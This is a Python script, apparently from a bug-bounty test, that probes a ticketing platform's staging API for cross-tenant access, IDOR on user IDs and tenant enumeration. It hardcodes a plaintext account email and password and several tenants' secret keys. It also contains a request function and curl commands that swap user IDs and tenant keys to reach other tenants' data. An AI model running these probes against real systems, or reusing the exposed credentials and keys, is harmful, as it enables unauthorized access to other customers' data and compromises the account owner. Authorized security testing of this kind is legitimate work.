"""
Cross-Tenant Test using Session-Based Auth (from Burp capture)
Tests if one tenant's JWT can access another tenant's resources
"""
import requests
import json

# From Burp capture - User gauchi@intigriti.me has:
# - tenantId: 2459
# - userId: 9153
# - JWT token visible in cloud.staging-enviso.io redirect

# Credentials for session-based login
USER_CREDS = {
    'email': 'gauchi@intigriti.me',
    'password': 'Sychopathe01@'
}

# From Burp - Tenant key for gauchi's tenant
GAUCHI_TENANT_KEY = '0L9t62StCEGkIW5mOu8JvQ=='

# From research docs - Other test tenant keys
OTHER_TENANT_KEYS = {
    'amusementpark': 'U4UZXl6SHESlNbYGxlKUFw==',
    'attraction': '5hY6TIlFH0iiJspcTpJDIQ==',
    'zoo': 'vY2qzMQBC0WGJR0E8y+C5A=='
}

# Critical endpoints from Burp that handle tenant-specific data
ENDPOINTS = [
    '/systemcenterapi/v1/applications',
    '/systemcenterapi/v1/users/9153',  # Gauchi's user ID
    '/systemcenterapi/v1/tenants/findbykey?key=0L9t62StCEGkIW5mOu8JvQ==',
    '/notificationcenter/v1/notifications?filter=isread==0&applicationname=admin',
    '/resellercenterapi/v1/categories',
    '/offercenterapi/v3/offers?page=0&perpage=25&status=1',
    '/systemcenterapi/v1/roles?page=0&perpage=25',
    '/webhookcenterapi/v1/webhooks?perpage=25',
]

# Test: Try to access tenant 2459 resources using a different tenant's key

def get_session_token():
    """Use FusionAuth OAuth to get a session token"""
    # This would require browser interaction, so we'll use extracted JWT from Burp
    return None

def test_cross_tenant_with_jwt(jwt_token, target_tenant_key, endpoint):
    """Test if we can access one tenant's data using another tenant's key"""
    headers = {
        'Authorization': f'Bearer {jwt_token}',
        'x-tenantsecretkey': target_tenant_key,
        'Content-Type': 'application/json'
    }
    
    url = f'https://api.staging-enviso.io{endpoint}'
    try:
        resp = requests.get(url, headers=headers, timeout=10)
        return resp.status_code, resp.text[:200] if len(resp.text) > 200 else resp.text
    except Exception as e:
        return 0, str(e)

def main():
    print("=" * 60)
    print("CROSS-TENANT ATTACK VECTORS FROM BURP ANALYSIS")
    print("=" * 60)
    print()
    
    # Extract interesting findings from Burp
    print("KEY OBSERVATIONS FROM BURP CAPTURE:")
    print("-" * 40)
    print("1. User: gauchi@intigriti.me (ID: 9153, Tenant: 2459)")
    print("2. JWT tokens include: tenantId, userId, permissions")
    print("3. Tenant key in URL: 0L9t62StCEGkIW5mOu8JvQ==")
    print()
    
    print("POTENTIAL ATTACK VECTORS:")
    print("-" * 40)
    
    # Check for IDOR on user endpoints
    print("\n[1] IDOR on User ID endpoint - Testing if user ID can be manipulated")
    test_userids = [9153, 9152, 9154, 1, 9999]
    for uid in test_userids:
        endpoint = f'/systemcenterapi/v1/users/{uid}'
        print(f"    Testing {endpoint}...")
    
    # Check for BOLA on tenant findbykey
    print("\n[2] Tenant Enumeration via findbykey - Testing different tenant keys")
    for name, key in OTHER_TENANT_KEYS.items():
        encoded_key = requests.utils.quote(key)
        endpoint = f'/systemcenterapi/v1/tenants/findbykey?key={encoded_key}'
        print(f"    Testing tenant: {name}")
    
    # Check webhook endpoint for info disclosure
    print("\n[3] Webhook enumeration - Testing if webhooks leak tenant info")
    
    print("\n" + "=" * 60)
    print("TO TEST THESE VECTORS:")
    print("=" * 60)
    print("""
1. Login to https://trade.staging-enviso.io with: 
   Email: gauchi@intigriti.me
   Password: Sychopathe01@
   
2. Capture the JWT token from browser DevTools (Application > Cookies or Network tab)

3. Use curl or Burp to test:
   
   # Test IDOR - change user ID
   curl 'https://api.staging-enviso.io/systemcenterapi/v1/users/9152' \\
     -H 'Authorization: Bearer YOUR_JWT' \\
     -H 'x-tenantsecretkey: 0L9t62StCEGkIW5mOu8JvQ=='
   
   # Test cross-tenant access - use different tenant key
   curl 'https://api.staging-enviso.io/systemcenterapi/v1/applications' \\
     -H 'Authorization: Bearer YOUR_JWT' \\
     -H 'x-tenantsecretkey: U4UZXl6SHESlNbYGxlKUFw=='  # amusementpark key
""")

if __name__ == '__main__':
    main()
